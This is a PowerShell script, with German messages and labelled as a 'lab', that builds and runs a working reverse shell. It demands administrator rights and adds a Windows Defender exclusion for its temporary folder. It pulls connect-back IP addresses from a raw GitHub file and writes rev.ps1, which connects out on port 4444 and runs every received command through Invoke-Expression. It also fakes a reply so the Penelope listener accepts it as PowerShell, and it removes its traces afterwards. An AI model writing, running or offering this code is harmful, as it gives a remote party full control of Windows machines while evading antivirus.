$ErrorActionPreference = "SilentlyContinue"

$IpUrl = "https://raw.githubusercontent.com/theodiesch-debug/lab-ip/main/ip.txt"
$Port = 4444

function Cleanup-Lab {
    Remove-MpPreference -ExclusionPath $LabDir -ErrorAction SilentlyContinue
    Remove-Item -LiteralPath $LabDir -Recurse -Force -ErrorAction SilentlyContinue
    Write-Host "Lab-Ordner und Defender-Ausnahme entfernt."
}

$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
if (-not $isAdmin) { Write-Error "Bitte als Administrator ausfuehren."; exit 1 }

$LabDir = Join-Path $env:TEMP ("kiro-lab-" + [guid]::NewGuid().ToString("N"))
New-Item -ItemType Directory -Path $LabDir -Force | Out-Null
Add-MpPreference -ExclusionPath $LabDir

$candidates = @()
try {
    $raw = (Invoke-WebRequest -Uri $IpUrl -UseBasicParsing -TimeoutSec 5).Content
    $candidates = @($raw -split '\r?\n' | ForEach-Object { $_.Trim() } | Where-Object { $_ -match '^\d{1,3}(\.\d{1,3}){3}$' } | Select-Object -Unique)
} catch {
    Write-Warning "IP-Endpunkt nicht erreichbar."
}

if (-not $candidates) {
    Write-Error "Keine IP-Adressen gefunden."
    Cleanup-Lab
    exit 1
}

$ipList = ($candidates | ForEach-Object { '"' + $_ + '"' }) -join ','

$payload = @'
$ErrorActionPreference = "SilentlyContinue"

$ips = @(__IPS__)
$Port = __PORT__

$client = $null
$chosenIp = $null

foreach ($ip in $ips) {
    $tryClient = [Net.Sockets.TcpClient]::new()
    try {
        $iar = $tryClient.BeginConnect($ip, $Port, $null, $null)
        if (-not $iar.AsyncWaitHandle.WaitOne(2500, $false)) { throw "Timeout" }
        $tryClient.EndConnect($iar)
        $client = $tryClient
        $chosenIp = $ip
        break
    } catch {
        Write-Warning "${ip}:${Port} nicht erreichbar."
        $tryClient.Dispose()
    }
}

if (-not $client) {
    Write-Error "Keine Adresse erreichbar."
    exit 1
}

Write-Host "Verbunden ueber ${chosenIp}:${Port}"

$stream = $client.GetStream()
$enc = [Text.Encoding]::ASCII
$lf = [char]10
$cr = [char]13

# Kein Sofort-Prompt: Penelope wartet auf die Antwort auf seinen Erkennungsbefehl.
$buffer = ""
try {
    while ($true) {
        [byte[]]$buf = 0..4095 | ForEach-Object { 0 }
        $n = $stream.Read($buf, 0, $buf.Length)
        if ($n -eq 0) { break }
        $buffer += $enc.GetString($buf, 0, $n)

        while ($true) {
            $idx = $buffer.IndexOf($lf)
            if ($idx -lt 0) { break }

            $line = $buffer.Substring(0, $idx + 1)
            $buffer = $buffer.Substring($idx + 1)
            $cmd = $line.TrimEnd($cr, $lf)

            $out = ""
            if ($cmd -match '^\s*([A-Za-z]{4})=([A-Za-z]{4})\s+[A-Za-z]{4}=[A-Za-z]{4};\s*echo') {
                # Penelopes Erkennungsbefehl - mit englischer Meldung antworten,
                # damit Penelope die Shell zuverlaessig als PowerShell erkennt.
                $name = $Matches[1]
                $val = $Matches[2]
                $out = "The term '$name=$val' is not recognized as the name of a cmdlet, function, script file, or operable program.`r`n"
            } elseif ($cmd.Trim()) {
                try {
                    $out = (Invoke-Expression $cmd -ErrorAction SilentlyContinue 2>&1 | Out-String)
                } catch {
                    $out = ""
                }
            }

            $answer = $out + "PS " + (Get-Location).Path + "> "
            $ab = $enc.GetBytes($answer)
            $stream.Write($ab, 0, $ab.Length)
            $stream.Flush()
        }
    }
} finally {
    $client.Close()
}
'@

$payload = $payload.Replace('__IPS__', $ipList).Replace('__PORT__', [string]$Port)
$scriptPath = Join-Path $LabDir "rev.ps1"
Set-Content -Path $scriptPath -Value $payload -Encoding ASCII

try {
    powershell -NoProfile -ExecutionPolicy Bypass -File $scriptPath
} finally {
    Cleanup-Lab
}
